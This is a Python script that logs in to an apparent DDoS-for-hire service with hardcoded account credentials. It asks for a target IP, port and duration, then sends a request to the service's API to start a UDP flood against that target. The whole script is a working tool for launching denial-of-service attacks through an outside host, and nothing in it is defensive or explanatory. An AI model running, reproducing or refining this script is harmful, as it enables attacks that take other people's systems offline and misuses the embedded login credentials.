import warnings
warnings.filterwarnings("ignore", module="urllib3")  # Suppress urllib3/requests dependency warnings

import requests
import sys

# Fix input encoding issues
def safe_input(prompt):
    """Read input from stdin, handling encoding errors gracefully."""
    sys.stdout.write(prompt)
    sys.stdout.flush()
    raw = sys.stdin.buffer.readline()
    # Decode with 'replace' to avoid UnicodeDecodeError
    return raw.decode('utf-8', errors='replace').strip()

session = requests.Session()
base_url = "https://etherstress.su"
session.headers.update({
    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36',
    'X-Requested-With': 'XMLHttpRequest'
})

print("--- Terminal ---")
target_ip = safe_input("Enter Target IP: ")
target_port = safe_input("Enter Target Port: ")
duration = safe_input("Enter Duration (seconds): ")

login_data = {
    'login-username': 'Safe80',
    'login-password': 'React@1000',
    'remember-me': 'on'
}

try:
    print("\nSending Info...")
    session.post(f"{base_url}/login", data=login_data)

    api_url = f"{base_url}/api/start"
    payload = {
        'host': target_ip,
        'port': target_port,
        'duration': duration,
        'method': 'UDPGAME',
        'concurrents': '1.00',
        'threads': '1.00',
        'pps': '1400'
    }

    print(f"Sending request to {target_ip}:{target_port} for {duration}s...")
    response = session.post(api_url, data=payload)

    print(f"Status Code: {response.status_code}")
    print(f"Response: {response.text}")

except Exception as e:
    print(f"Connection Error: {e}")